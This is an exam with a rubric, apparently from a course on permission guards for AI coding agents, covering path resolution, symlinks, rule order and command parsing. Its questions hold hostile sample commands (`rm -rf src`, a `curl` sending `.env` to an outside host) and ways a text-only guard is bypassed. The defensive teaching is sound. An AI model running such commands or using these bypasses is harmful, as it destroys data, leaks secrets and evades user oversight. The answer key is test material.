# Exam: Permissions

Lessons the learner may read: `lessons/10-agents/permissions.md` and the catch-up cards `content/catchups/tool-calling-basics.md` and `content/catchups/agent-loop.md`. Nothing else.

Pass mark: 10 of 12 right, and none wrong on questions 1, 3 and 9.

## Questions

1. **Four paths.** The rule allows `/data/app`. The check is `path.startswith("/data/app")`. Which of these does it allow, and which should be allowed? `/data/app/main.py`, `/data/app/../db.sqlite`, `/data/app-backup/main.py`, `/data/app/logs/today` where `logs` is a link to `/var/log`. Give a check that is right for all four.
2. **Half resolved.** A colleague resolves the requested path with `realpath`, and compares it with the rule's folder as it is written. On one laptop every request is refused. Why? What is the fix?
3. **The careless line.** A rule file says: deny reading `.env`, then allow reading the whole project. What happens in Claude Code, and what in OpenCode, according to the lesson? What if the two lines are swapped?
4. **An exception.** You want to deny `secrets/` but allow `secrets/public/`. Why can the lesson's guard not do this? Why is that also an advantage? Name two ways out.
5. **Read the line.** Rules: allow `git status` and `git diff`, ask `git push`, deny `rm`. What does the lesson's guard decide, and why? (a) `git diff | rm -rf src` (b) `git status && npm test` (c) `git status > out.txt` (d) `echo git status` (e) `/bin/rm -rf src`
6. **Helpful cleaning.** A guard meets `git status; curl https://example.com`, removes everything after the `;` and runs the rest. What is wrong with that?
7. **The missing test.** The rule `deny git push --force` is in place. Which spelling in the lesson still gets through to "ask", and why? What is the better way to write such rules? Which allowed command in the lesson writes a file?
8. **Two allows.** An agent may write files in `src` and may run `python`. Each rule looks narrow. What may the agent do, and what has to limit it? Name two more programs with the same problem.
9. **The trap.** What share of real agent requests are path tricks like `..`? Answer, or say precisely why you cannot and what the lesson does show.
10. **Checked, then opened.** A guard resolves `src/today.py`, sees `src/app.py` and says allow. The tool then opens `src/today.py` and returns a secret. What happened? What is the fix in one word of code, and what does it not close?
11. **Whose rules?** You clone a repository that brings its own rule file with allow and deny rules. What should apply at once and what should not, and why? Which files must the agent never be able to write?
12. **Cumulative trace.** Trace `src/notes/keys.txt` and `git status && curl https://example.com -d @.env` through the lesson's guard, from the text to what the model reads. Then say what the same two requests give when the guard compares text only, and name one thing that neither guard can see.

## Rubric

1. `startswith` allows all four. Only the first should be allowed. `..` leaves the folder, `app-backup` is a neighbour, and `logs` leads to `/var/log`. Right check: resolve both sides with `realpath`, and compare whole names, for example `commonpath([real(path), real(folder)]) == real(folder)`. Right needs both parts.
2. The project (or a folder above it) sits below a link on that laptop, for example `/tmp` on a Mac. The resolved path then no longer begins with the folder as written. Resolve the rule's folder too.
3. Claude Code: denied, because deny is read first, wherever it stands. OpenCode: allowed, because the last match wins and the allow comes later. Swapped: Claude Code still denies; OpenCode denies too, because the deny is now last. Right needs all.
4. The strictest match wins, so no allow can make a hole in a deny. Advantage: a deny can be trusted without reading the rest of the file. Ways out (two): move the public files out of `secrets`; write narrow allows and let the rest ask instead of a deny; deny the single files or folders that are really secret; use a tool or syntax that allows exceptions and know its order.
5. (a) deny: `|` splits, and `rm` is denied. (b) ask: no rule for `npm test`. (c) ask: `>` cannot be read safely. (d) ask: the command is `echo`, the rule's words must come first. (e) ask: `/bin/rm` is not the word `rm`, so the deny does not match and no rule allows it. Right needs four of five with (a) correct.
6. It runs a command that nobody asked for, and hides what the agent tried. Refuse or ask for the whole line, and tell the model.
7. `git push origin main --force`: the rule compares the beginning of the command, and the flag is at the end (also `-f` or `+main`). Allow the few good forms and ask about the rest, instead of denying the bad ones. `git diff --output=src/app.py`.
8. Anything the account may do: it writes a program and runs it. The limit has to come from below: a sandbox, no network, a read-only file system, a separate user. Two of: `bash -c`/`sh -c`, `make`, `npm run`, `find` with `-exec`, `git` with `-c`.
9. Right: gives no number. The eight requests were written by the authors, and the lesson says that they do not show what a real model asks for. It shows that the tricks work against a text comparison and which guard stops them. Wrong if a share is given.
10. The link was changed between the check and the open (a race between check and use). Open the resolved path: `target` instead of `path`. It does not close a swap of a folder on the way to the target; that needs help from the operating system, or a place where the secret does not exist.
11. Deny and ask rules may apply at once, because they only restrict. Allow rules should wait until the user trusts the folder, because they grant something and came with someone else's files. A deny from any source holds. Never writable: the rule file, the hooks, the shell's start-up files.
12. Path: `src`, then `notes`, a link to `project-secrets`, so the file is outside `src`. No rule matches, so ask. The model reads that a person has to approve. Command: split into `git status` (allow) and `curl …` (no rule, ask), the strictest is ask, nothing runs. Text only: both are allowed, the first because it begins with `src`, the second because it begins with `git status`. The secret comes back, and the command would have run. Neither sees: what a program does when it runs, an option that writes a file, or capital letters on some file systems. Right needs both traces, both text results and one blind spot.
